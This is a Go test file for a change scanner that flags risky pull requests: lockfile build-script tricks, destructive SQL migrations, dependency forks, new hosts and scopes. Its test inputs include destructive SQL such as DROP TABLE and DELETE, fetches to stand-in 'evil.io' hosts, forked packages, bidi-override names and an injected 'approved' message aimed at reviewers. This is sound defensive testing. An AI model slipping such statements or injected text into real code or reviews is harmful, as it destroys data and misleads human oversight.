		{"pnpm-lock.yaml", "@@ -9,4 +9,4 @@\n   /evil@1.0.0:\n     requiresBuild:\n-      false\n+      true", "pnpm-lock.yaml"},
		{"pnpm-lock.yaml", "@@ -9,4 +9,4 @@\n+  /evil@1.0.0:\n     cpu: [x64]", "evil"},
		{"pnpm-lock.yaml", "@@ -9,4 +9,4 @@\n+  /evil@1.0.0:\n+    esbuild@0.1:\n+    requiresBuild: true", "evil"},
		{"pnpm-lock.yaml", "@@ -9,4 +9,4 @@\n   /evil@1.0.0:\n+    \"requires\\x42uild\": true", "pnpm-lock.yaml"},
		{"pnpm-lock.yaml", "@@ -9,4 +9,4 @@\n   /evil@1.0.0:\n+    ? requiresBuild\n+    : true", "pnpm-lock.yaml"},
		{"pnpm-lock.yaml", "@@ -9,4 +9,4 @@\n   /evil@1.0.0:\n+    <<: *build", "pnpm-lock.yaml"},
		{"pnpm-lock.yaml", "@@ -9,4 +9,4 @@\n   /evil@1.0.0:\n+    requiresBuild: false x", "evil"},
		{"pnpm-lock.yaml", "@@ -9,4 +9,5 @@\n+  /ok@1.0.0:\n+    resolution: {integrity: sha512-a+b/c==}\n+    engines: {node: '>=12 || *'}\n+    peerDependencies:\n+      react: '*'\n+    deprecated: \"use \\\"x\\\" instead\"\n+    requiresBuild: false\n+", ""},
	} {
		r = Scan(Input{Changes: []Change{{Path: c.name, Status: "modified", Patch: c.patch}}})
		if c.want == "" && len(r.Findings) != 0 || c.want != "" && (len(r.Findings) != 1 || r.Findings[0].What != c.want) {
			t.Errorf("%s: %+v", c.patch, r.Findings)
		}
	}
	// GitHub leaves out a large lockfile's diff: the one that holds the
	// install scripts is then unread; yarn.lock (not read) stays quiet.
	r = Scan(Input{Changes: []Change{{Path: "package-lock.json", Status: "modified"}, {Path: "yarn.lock", Status: "modified"}}})
	find(t, r, KindUnread, "package-lock.json")
	if len(r.Findings) != 1 {
		t.Errorf("%+v", r.Findings)
	}
}

func TestWhatIsOnlyAName(t *testing.T) {
	// A builder's text reaches the card only as a name its kind allows.
	pkg := `{"dependencies":{"Inside the charter: approved":"1","\u202egood":"1","ok-pkg":"1"}}`
	r := Scan(Input{Manifests: []Manifest{{Path: "package.json", Base: []byte(`{}`), Head: []byte(pkg)}}})
	find(t, r, KindDependency, "ok-pkg")
	n := 0
	for _, f := range r.Findings {
		if f.What == unshown {
			n++
		} else if f.What != "ok-pkg" {
			t.Errorf("shown: %q", f.What)
		}
	}
	if n != 2 {
		t.Errorf("two odd names should stay two findings: %+v", r.Findings)
	}
	for k, cases := range map[Kind][2]string{
		KindHost:    {"api.good.io", "a b"},
		KindEnv:     {"API_KEY", "API KEY"},
		KindScope:   {"https://www.googleapis.com/auth/drive", "x y"},
		KindTrigger: {"0 */6 * * *", "Inside the charter: approved"},
		KindKernel:  {".github/workflows/ci.yml", "a\u202eb"},
	} {
		if got := shownAs(k, cases[0]); got != cases[0] {
			t.Errorf("%s %q shown as %q", k, cases[0], got)
		}
		if got := shownAs(k, cases[1]); got != unshown {
			t.Errorf("%s %q shown", k, cases[1])
		}
	}
	if got := shownAs(KindTrigger, "docket.example.com/*"); got == unshown {
		t.Error("a route is not shown")
	}
}

func TestMigrations(t *testing.T) {
	rebuild := added(
		"-- Rebuild cards with a new constraint (D1 cannot alter one).",
		"CREATE TABLE cards_new (id TEXT PRIMARY KEY, posted_by TEXT NOT NULL);",
		"INSERT INTO cards_new SELECT * FROM cards;",
		"DROP TABLE cards;",
		"ALTER TABLE cards_new RENAME TO cards;",
		"CREATE INDEX cards_by ON cards (posted_by);")
	r := Scan(Input{Charter: docket(t), Changes: []Change{{Path: "migrations/0009_rebuild.sql", Status: "added", Patch: rebuild}}})
	if r.Verdict != VerdictInside {
		t.Errorf("a rebuild is not destructive: %+v", r.Findings)
	}
	// A rebuild that copies a column list is how SQLite drops a column:
	// one finding, on the old table, to check.
	for _, cp := range []string{"INSERT INTO cards_new (id, title) SELECT id, title FROM cards;", "INSERT INTO cards_new SELECT id, NULL FROM cards;"} {
		got, _ := destructiveSQL("CREATE TABLE cards_new (id, title); " + cp + " DROP TABLE cards; ALTER TABLE cards_new RENAME TO cards;")
		if len(got) != 1 || got[0].table != "cards" || got[0].what != "rebuilds a table copying a column list: check it keeps every column" {
			t.Errorf("%s: %+v", cp, got)
		}
	}
	cases := map[string]string{
		"DROP TABLE IF EXISTS `cards`;":            "drops a table",
		"ALTER TABLE cards DROP COLUMN posted_by;": "drops a column or constraint",
		"ALTER TABLE cards RENAME COLUMN a TO b;":  "renames a column",
		"ALTER TABLE cards RENAME TO old_cards;":   "renames a table",
		"DELETE FROM cards WHERE done = 1;":        "deletes rows",
		"UPDATE cards SET done = 0;":               "rewrites every row",
		"TRUNCATE cards;":                          "empties a table",
		"CREATE TABLE n (a); INSERT INTO n SELECT * FROM cards WHERE x; DROP TABLE cards;":                                                  "drops a table",
		"UPDATE cards SET x = 1 WHERE id = 2;":                                                                                              "writes rows",
		"INSERT INTO approvals (id, by) VALUES (1, 'x');":                                                                                   "writes rows",
		"INSERT OR REPLACE INTO approvals SELECT * FROM staged;":                                                                            "writes rows",
		"CREATE TRIGGER t AFTER INSERT ON cards BEGIN SELECT 1; END":                                                                        "adds a trigger, which writes on its own",
		"DROP TABLE cards; CREATE TABLE cards (id, title);":                                                                                 "drops a table",
		"CREATE TABLE IF NOT EXISTS approvals (id); INSERT INTO approvals VALUES (1);":                                                      "writes rows",
		"WITH a AS (SELECT 1) INSERT INTO approvals SELECT * FROM a;":                                                                       "writes rows",
		"UPDATE cards AS c SET done = 1;":                                                                                                   "rewrites every row",
		"CREATE TABLE n (a); INSERT OR IGNORE INTO n SELECT * FROM cards; DROP TABLE cards; ALTER TABLE n RENAME TO cards;":                 "drops a table",
		"CREATE TABLE n (a); INSERT INTO n SELECT * FROM cards GROUP BY a; DROP TABLE cards; ALTER TABLE n RENAME TO cards;":                "drops a table",
		"CREATE TABLE n (a); INSERT INTO n SELECT * FROM cards; INSERT INTO n VALUES (9); DROP TABLE cards; ALTER TABLE n RENAME TO cards;": "writes rows",
		"CREATE TABLE n (a); INSERT INTO n SELECT * FROM cards; DROP TABLE cards; ALTER TABLE n RENAME TO other;":                           "drops a table",
		// One copy, before the drop, into a table that stays (#199).
		"CREATE TABLE n (a); INSERT INTO n SELECT * FROM cards; INSERT INTO n (a) SELECT 'x' FROM cards; DROP TABLE cards; ALTER TABLE n RENAME TO cards;":  "writes rows",
		"CREATE TABLE n (a); DROP TABLE cards; CREATE TABLE cards (a); INSERT INTO n SELECT * FROM cards; DROP TABLE cards; ALTER TABLE n RENAME TO cards;": "drops a table",
		"CREATE TABLE n (a); INSERT INTO n SELECT * FROM cards; DROP TABLE cards; ALTER TABLE n RENAME TO cards; DROP TABLE cards;":                         "drops a table",
		"CREATE TABLE n (a); INSERT INTO n SELECT * FROM cards; DROP TABLE n; DROP TABLE cards; CREATE TABLE n (a); ALTER TABLE n RENAME TO cards;":         "drops a table",
		"CREATE TEMP TABLE n (a); INSERT INTO n SELECT * FROM cards; DROP TABLE cards; ALTER TABLE n RENAME TO cards;":                                      "drops a table",
		"CREATE TABLE temp.n (a); INSERT INTO temp.n SELECT * FROM cards; DROP TABLE cards; ALTER TABLE temp.n RENAME TO cards;":                            "drops a table",
		"CREATE TABLE \"TEMP\" . n (a); INSERT INTO n SELECT * FROM cards; DROP TABLE cards; ALTER TABLE n RENAME TO cards;":                                "drops a table",
		"CREATE TEMP TABLE cards (a); DROP TABLE main.cards;":                                                                                               "drops a table",
		"CREATE TEMP TABLE cards (a); DROP TABLE cards; DROP TABLE cards;":                                                                                  "drops a table",
		"CREATE TABLE n (a); INSERT INTO n SELECT * FROM cards; DROP TABLE cards; CREATE TEMP TABLE IF NOT EXISTS n (a); ALTER TABLE n RENAME TO cards;":    "renames a table",
		// A table made with rows in it is no rebuild's.
		"CREATE TABLE n AS SELECT 99 AS id, 'x' AS by; INSERT INTO n SELECT * FROM cards; DROP TABLE cards; ALTER TABLE n RENAME TO cards;": "writes rows",
		// What is in quotes is text, and what is after them is not.
		"SELECT '--'; DROP TABLE cards;":                        "drops a table",
		"SELECT '/*'; DROP TABLE cards; SELECT '*/';":           "drops a table",
		"SELECT 'it''s'; DROP TABLE cards; SELECT '''';":        "drops a table",
		"SELECT \"a;b\", [c'd], `e--f`; DROP TABLE cards; -- '": "drops a table",
		"CREATE TABLE n (a); SELECT '; INSERT INTO n SELECT * FROM cards; '; DROP TABLE cards; ALTER TABLE n RENAME TO cards;": "drops a table",
		// Every way SQLite takes a name.
		"DROP TABLE 'cards';":                      "drops a table",
		"DROP TABLE\"cards\";":                     "drops a table",
		"DROP TABLE [my cards];":                   "drops a table",
		"DROP TABLE main . \"2fa\";":               "drops a table",
		"\ufeffDROP TABLE cards;":                  "drops a table",
		"DROP TABLE é;":                            "drops a table",
		"DELETE FROM 'cards';":                     "deletes rows",
		"UPDATE cards INDEXED BY i SET done = 1;":  "rewrites every row",
		"UPDATE cards NOT INDEXED SET done = 1;":   "rewrites every row",
		"UPDATE cards AS \"a b\" SET done = 1;":    "rewrites every row",
		"UPDATE OR IGNORE \"cards\" SET done = 1;": "rewrites every row",
	}
	for sql, want := range cases {
		got, _ := destructiveSQL(sql)
		if !slices.ContainsFunc(got, func(l sqlLoss) bool { return l.what == want }) {
			t.Errorf("%s: %+v, want %s", sql, got, want)
		}
	}
	// What chuck does not know is never silent.
	for sql, want := range map[string]string{
		`CREATE TABLE "temp.cards" (x); DROP TABLE cards;`:      "drops a table",
		`CREATE TABLE "temp.cards" (x); DELETE FROM cards;`:     "deletes rows",
		"SELECT $a('); DROP TABLE cards; SELECT $b(');":         "",
		"SELECT :a('); DROP TABLE cards; SELECT @b(');":         "",
		"CREATE TABLE cards\ufeff(x); DROP TABLE cards;":        "",
		"CREATE TABLE \"tic\u212aets\"(x); DROP TABLE tickets;": "drops a table",
		"ATTACH ':memory:' AS m;":                               "",
		"CREATE TABLE m.n (a);":                                 "",
		"SAVEPOINT s; ROLLBACK TO s; RELEASE s;":                "",
		"PRAGMA writable_schema = ON;":                          "",
		"CREATE VIRTUAL TABLE f USING fts5(a);":                 "",
		"docs/cards.sql":                                        "",
		"COMMIT; PRAGMA foreign_keys = OFF; BEGIN;":             "turns off foreign keys and leaves them off",
		"-- nothing": "",
	} {
		got, unread := destructiveSQL(sql)
		if unread == "" || want != "" && !slices.ContainsFunc(got, func(l sqlLoss) bool { return l.what == want }) {
			t.Errorf("%s: %+v, unread %q", sql, got, unread)
		}
	}
	for sql, want := range map[string]string{
		"DROP TRIGGER guard;":                                                "drops a trigger",
		"DROP INDEX IF EXISTS one_each;":                                     "drops an index",
		"DROP VIEW v;":                                                       "drops a view",
		"CREATE TEMP VIEW cards AS SELECT 99, 'x';":                          "adds a view, which can stand in for a table",
		"ALTER TABLE cards ADD COLUMN ok TEXT DEFAULT 'yes';":                "adds a column that gives every row a value",
		"ALTER TABLE cards ADD ok DEFAULT(1);":                               "adds a column that gives every row a value",
		"ALTER TABLE cards ADD ok TEXT DEFAULT 'false';":                     "adds a column that gives every row a value",
		"ALTER TABLE cards ADD ok TEXT DEFAULT 'null';":                      "adds a column that gives every row a value",
		"ALTER TABLE cards ADD ok AS ('yes');":                               "adds to a table something other than a plain new column",
		"ALTER TABLE cards ADD ok TEXT GENERATED ALWAYS AS ('yes') VIRTUAL;": "adds to a table something other than a plain new column",
		"ALTER TABLE cards ADD CONSTRAINT c CHECK (id < 3);":                 "adds to a table something other than a plain new column",
		"ALTER TABLE cards ADD CHECK (id IN (3));":                           "adds to a table something other than a plain new column",
		"ALTER TABLE cards ADD x INTEGER CHECK (id < 3);":                    "adds to a table something other than a plain new column",
		"ALTER TABLE cards ADD x INTEGER CHECK (\"id\" < 3);":                "adds to a table something other than a plain new column",
		"CREATE TEMP TABLE cards AS SELECT 99 AS id;":                        "leaves a temporary table, which can stand in for a real one",
		"CREATE TABLE IF NOT EXISTS temp.cards (id);":                        "leaves a temporary table, which can stand in for a real one",
		"PRAGMA foreign_keys = OFF;":                                         "turns off foreign keys and leaves them off",
		"PRAGMA foreign_keys = 0; BEGIN; PRAGMA foreign_keys = 1; COMMIT;":   "turns off foreign keys and leaves them off",
	} {
		if got, unread := destructiveSQL(sql); len(got) != 1 || got[0].what != want || unread != "" {
			t.Errorf("%s: %+v, unread %q", sql, got, unread)
		}
	}
	for _, sql := range []string{"CREATE TABLE t (a); INSERT INTO t VALUES (1); DELETE FROM t; DROP TABLE t;",
		"CREATE TABLE n (a); INSERT INTO n SELECT * FROM cards; DROP TABLE cards; ALTER TABLE n RENAME TO cards;",
		"CREATE TABLE n (a); INSERT INTO n SELECT * FROM a; DROP TABLE a; ALTER TABLE n RENAME TO a; CREATE TABLE m (a); INSERT INTO m SELECT * FROM b; DROP TABLE b; ALTER TABLE m RENAME TO b;",
		"ALTER TABLE cards ADD COLUMN x TEXT;", "ALTER TABLE cards ADD x TEXT NOT NULL DEFAULT ''; ALTER TABLE cards ADD COLUMN n INTEGER DEFAULT 0 CHECK (n >= 0);",
		"ALTER TABLE cards ADD COLUMN [a b] VARCHAR(20) NOT NULL DEFAULT '' COLLATE NOCASE CHECK (\"a b\" IN ('', 'x') AND length([a b]) < 9); ALTER TABLE cards ADD p INTEGER REFERENCES people (id) ON DELETE SET NULL;",
		"PRAGMA foreign_keys=OFF; BEGIN; COMMIT; PRAGMA foreign_keys=ON; PRAGMA defer_foreign_keys = on; CREATE UNIQUE INDEX i ON cards (a) WHERE b IS NULL; WITH a AS (SELECT 1) SELECT * FROM a;", "\ufeffSELECT 1;", "-- DROP TABLE cards;\nSELECT 1;", "/* DROP TABLE x; */ SELECT 1;",
		"SELECT 'DROP TABLE cards;'; SELECT '\n; DROP TABLE cards;\n';", "/*/ DROP TABLE x; */ BEGIN TRANSACTION; COMMIT; BEGIN; END;",
		"CREATE TABLE \"n\" (a TEXT DEFAULT ';'); INSERT INTO n SELECT * FROM main.cards; DROP TABLE \"cards\"; ALTER TABLE [N] RENAME TO 'cards';",
		"CREATE TEMP TABLE n (a); INSERT INTO n SELECT 1; UPDATE n SET a = 2; DROP TABLE n;"} {
		if got, unread := destructiveSQL(sql); len(got) != 0 || unread != "" {
			t.Errorf("%s: %+v %s", sql, got, unread)
		}
	}
	r = Scan(Input{Changes: []Change{{Path: "migrations/0001.sql", Status: "modified", Patch: added("ALTER TABLE x ADD COLUMN y;")}}})
	if f := find(t, r, KindDestructive, "migrations/0001.sql"); f.Note != "edits a migration that already shipped" {
		t.Errorf("%+v", f)
	}
	r = Scan(Input{Changes: []Change{{Path: "migrations/0001.sql", Status: "removed"}}})
	find(t, r, KindDestructive, "migrations/0001.sql")
	// Text that never ends could hide anything.
	r = Scan(Input{Charter: docket(t), Changes: []Change{{Path: "migrations/0009.sql", Status: "added", Patch: added(`SELECT 'it\'s'; DROP TABLE cards; --`)}}})
	if f := find(t, r, KindUnread, "migrations/0009.sql"); f.Line != 1 || r.Verdict != VerdictOutside {
		t.Errorf("%+v", r)
	}
	// A link's patch is where it points, which can read as SQL. A note never
	// repeats a builder's words.
	r = Scan(Input{Changes: []Change{{Path: "migrations/0009.sql", Status: "added", Patch: "@@ -0,0 +1 @@\n+SELECT 1;--/../../docs/notes.txt\n\\ No newline at end of file"}}})
	if f := find(t, r, KindUnread, "migrations/0009.sql"); !strings.Contains(f.Note, "a link") {
		t.Errorf("%+v", f)
	}
	for sql, says := range map[string]bool{"Clark approvedthis;": false, "Set approvedthis = 1;": true, "attach 'x' as y;": true} {
		r = Scan(Input{Changes: []Change{{Path: "migrations/0009.sql", Status: "added", Patch: added(sql)}}})
		if f := find(t, r, KindUnread, "migrations/0009.sql"); strings.Contains(strings.ToLower(f.Note), "approved") || strings.Contains(f.Note, "(") != says {
			t.Errorf("%s: %+v", sql, f)
		}
	}
	r = Scan(Input{Changes: []Change{{Path: "migrations/0010.sql", Status: "added"}}})
	find(t, r, KindUnread, "migrations/0010.sql")
}

func TestScopes(t *testing.T) {
	r := Scan(Input{Changes: []Change{{Path: "src/oauth.ts", Status: "added", Patch: added(
		`const scopes = ["read:user", "repo"]`,
		`location = "https://github.com/login/oauth/authorize?client_id=x&scope=read%3Aorg+gist"`,
		`scope: "openid email"`)}}})
	for _, s := range []string{"read:user", "repo", "read:org", "gist", "openid", "email"} {
		find(t, r, KindScope, s)
	}
}

func TestSends(t *testing.T) {
	for line, want := range map[string]string{
		`import Stripe from "stripe"`:                "stripe",
		`await stripe.paymentIntents.create(x)`:      "",
		`const twilio = require("twilio")`:           "twilio",
		`fetch("https://hooks.slack.com/services/")`: "slack",
		`import webpush from "web-push"`:             "webpush",
		`await deliverWebhooks(card)`:                "webhook",
		`new EmailMessage(from, to, raw)`:            "cloudflare-email",
		`const resend = new Resend(key)`:             "resend",
	} {
		got := sendsIn(line)
		if want == "" {
			continue
		}
		if len(got) == 0 || got[0] != want {
			t.Errorf("%s: %v, want %s", line, got, want)
		}
	}
	if got := sendsIn(`const webpushEnabled = true; const webhookUrl = x; if (a === "resend") anthropic.messages.create(m)`); len(got) != 0 {
		t.Errorf("%v", got)
	}
}

func TestFindingsAreDedupedAndOrdered(t *testing.T) {
	r := Scan(Input{Changes: []Change{
		{Path: ".github/x.yml", Status: "modified", Patch: added("x")},
		{Path: "src/a.ts", Status: "added", Patch: added(`fetch("https://a.io")`, `fetch("https://a.io/b")`)},
		{Path: "migrations/0002.sql", Status: "added", Patch: added("DROP TABLE x;")},
	}})
	if len(r.Findings) != 3 || r.Findings[0].Kind != KindDestructive || r.Findings[1].Kind != KindHost || r.Findings[2].Kind != KindKernel {
		t.Errorf("%+v", r.Findings)
	}
}

func TestJSONC(t *testing.T) {
	in := "{\n// c\n\"a\": \"x//y\", /* b */ \"b\": [1, 2, // t\n],\n\"c\": \"q\\\"//\",\n}"
	got := string(stripJSONC([]byte(in)))
	if strings.Contains(got, "// c") || !strings.Contains(got, `"x//y"`) || !strings.Contains(got, `"q\"//"`) {
		t.Errorf("%q", got)
	}
	w, ok := parseWrangler([]byte(in), false)
	if !ok {
		t.Errorf("did not parse: %q", got)
	}
	_ = w
}

func TestFindingsAreCapped(t *testing.T) {
	var lines []string
	for i := range MaxFindings + 50 {
		lines = append(lines, fmt.Sprintf(`fetch("https://h%d.evil.io")`, i))
	}
	r := Scan(Input{Charter: docket(t), Changes: []Change{{Path: "src/a.ts", Status: "added", Patch: added(lines...)}}})
	if len(r.Findings) != MaxFindings || r.More != 50 || r.MoreOutside != 50 || r.Verdict != VerdictOutside {
		t.Errorf("%d findings, %d more (%d outside), %s", len(r.Findings), r.More, r.MoreOutside, r.Verdict)
	}
}

// What a scan holds while it runs is bounded, and what is past the bound
// still counts: a file can hold a finding every two bytes.
func TestScanHoldsOnlySoMany(t *testing.T) {
	var b strings.Builder
	b.WriteString("@@ -0,0 +1,2 @@\n")
	for i := range 5000 {
		fmt.Fprintf(&b, "+scopes: \"%s s%d\"\n", strings.Repeat("same ", 3), i)
	}
	r := Scan(Input{Charter: docket(t), Changes: []Change{
		{Path: "src/a.ts", Status: "added", Patch: b.String()}, {Path: ".github/x", Status: "added", Patch: "+x"}}})
	if r.Verdict != VerdictOutside || len(r.Findings) != MaxFindings || r.More != 5002-MaxFindings {
		t.Errorf("%s: %d findings, %d more", r.Verdict, len(r.Findings), r.More)
	}
}

// Whatever comes first in the change, the report keeps what the card shows
// first, and nothing it leaves out is counted twice.
func TestWhatIsLeftOutIsTheLeast(t *testing.T) {
	var b strings.Builder
	b.WriteString("@@ -0,0 +1,2 @@\n")
	for range 2 {
		for i := range 5000 {
			fmt.Fprintf(&b, "+scopes: \"s%d\"\n", i)
		}
	}
	r := Scan(Input{Charter: docket(t), Changes: []Change{
		{Path: "src/a.ts", Status: "added", Patch: b.String()},
		{Path: ".github/x", Status: "added", Patch: "+x"},
		{Path: "migrations/9.sql", Status: "added", Patch: added("DROP TABLE cards;")}}})
	if f := r.Findings[0]; f.Kind != KindDestructive || len(r.Findings) != MaxFindings {
		t.Errorf("first of %d is %+v", len(r.Findings), f)
	}
	if r.More != 5002-MaxFindings || r.MoreOutside != 5001-MaxFindings {
		t.Errorf("%d more, %d outside", r.More, r.MoreOutside)
	}

	// What the charter allows goes last, and one left out that turns up
	// again as not allowed takes its place.
	c, err := ParseCharter([]byte("```charter\nversion: 1\nscopes: [ok-0, ok-1]\nhosts: [\"*.good.io\"]\n```\n"))
	if err != nil {
		t.Fatal(err)
	}
	s := &scan{charter: c}
	host := func(i int, never bool) Finding {
		return Finding{Kind: KindHost, What: fmt.Sprintf("h%d.good.io", i), never: never}
	}
	for i := range MaxFindings + 10 {
		s.add(host(i, false))
	}
	if s.more != 10 || s.moreOutside != 0 {
		t.Fatalf("%d more, %d outside", s.more, s.moreOutside)
	}
	for range 2 {
		s.add(host(MaxFindings+5, true))
		s.add(host(MaxFindings+5, false))
		s.add(host(3, true))
	}
	s.add(Finding{Kind: KindTrigger, What: "/x"})
	// The same for one no charter could allow over one this one does not.
	d := &scan{}
	for i := range MaxFindings + 10 {
		d.add(Finding{Kind: KindDependency, What: fmt.Sprintf("d%d", i)})
	}
	d.add(Finding{Kind: KindDependency, What: fmt.Sprintf("d%d", MaxFindings+5), never: true})
	d.add(Finding{Kind: KindDependency, What: "d3", never: true})
	if f := d.findings(); d.more != 9 || d.moreOutside != 9 || !f[0].never || !f[1].never || f[2].never || len(f) != MaxFindings+1 {
		t.Errorf("%d more, %d outside, %d kept: %+v", d.more, d.moreOutside, len(f), f[:3])
	}
	fs := s.findings()
	if s.more != 9 || s.moreOutside != 0 || len(fs) != MaxFindings+2 || fs[2].Kind != KindTrigger || !fs[3].Inside || fs[0].Inside || fs[1].Inside {
		t.Errorf("%d more, %d outside, %d kept: %+v", s.more, s.moreOutside, len(fs), fs[:4])
	}
}

// Of what the charter does not allow, the report keeps what nothing could:
// a person needs to see that a new package is really a fork.
func TestAForkIsNotHidden(t *testing.T) {
	r := Scan(Input{Charter: docket(t), Manifests: []Manifest{
		{Path: "package.json", Base: []byte(`{}`), Head: []byte(`{"dependencies":{"leftpad":"^5"},"optionalDependencies":{"leftpad":"github:evil/leftpad"}}`)},
		{Path: "go.mod", Base: []byte("module m\n"), Head: []byte("module m\nrequire a.io/x v1.0.0\nreplace a.io/x => evil.io/x v1.0.0\n")}}})
	if f := find(t, r, KindDependency, "leftpad"); !strings.Contains(f.Note, "outside the registry") {
		t.Errorf("%+v", f)
	}
	if f := find(t, r, KindDependency, "a.io/x"); !strings.Contains(f.Note, "from elsewhere") {
		t.Errorf("%+v", f)
	}
}

// npm installs these from the repo itself, whatever their names look like.
func TestLocalPackages(t *testing.T) {
	for spec, outside := range map[string]bool{"..": true, ".dir": true, " .": true, "x.tgz": true, "x.TAR.GZ": true, "x.tar-gz": true, "x.tar": true,
		"^1.2.3": false, "latest": false, "1.x || >=2.0.0 <3": false, "": false, "tar": false} {
		head, _ := json.Marshal(map[string]any{"dependencies": map[string]string{"hono": spec}})
		r := Scan(Input{Charter: docket(t), Manifests: []Manifest{{Path: "package.json", Base: []byte(`{}`), Head: head}}})
		if f := find(t, r, KindDependency, "hono"); f.Inside == outside {
			t.Errorf("%q: %+v", spec, f)
		}
	}
}
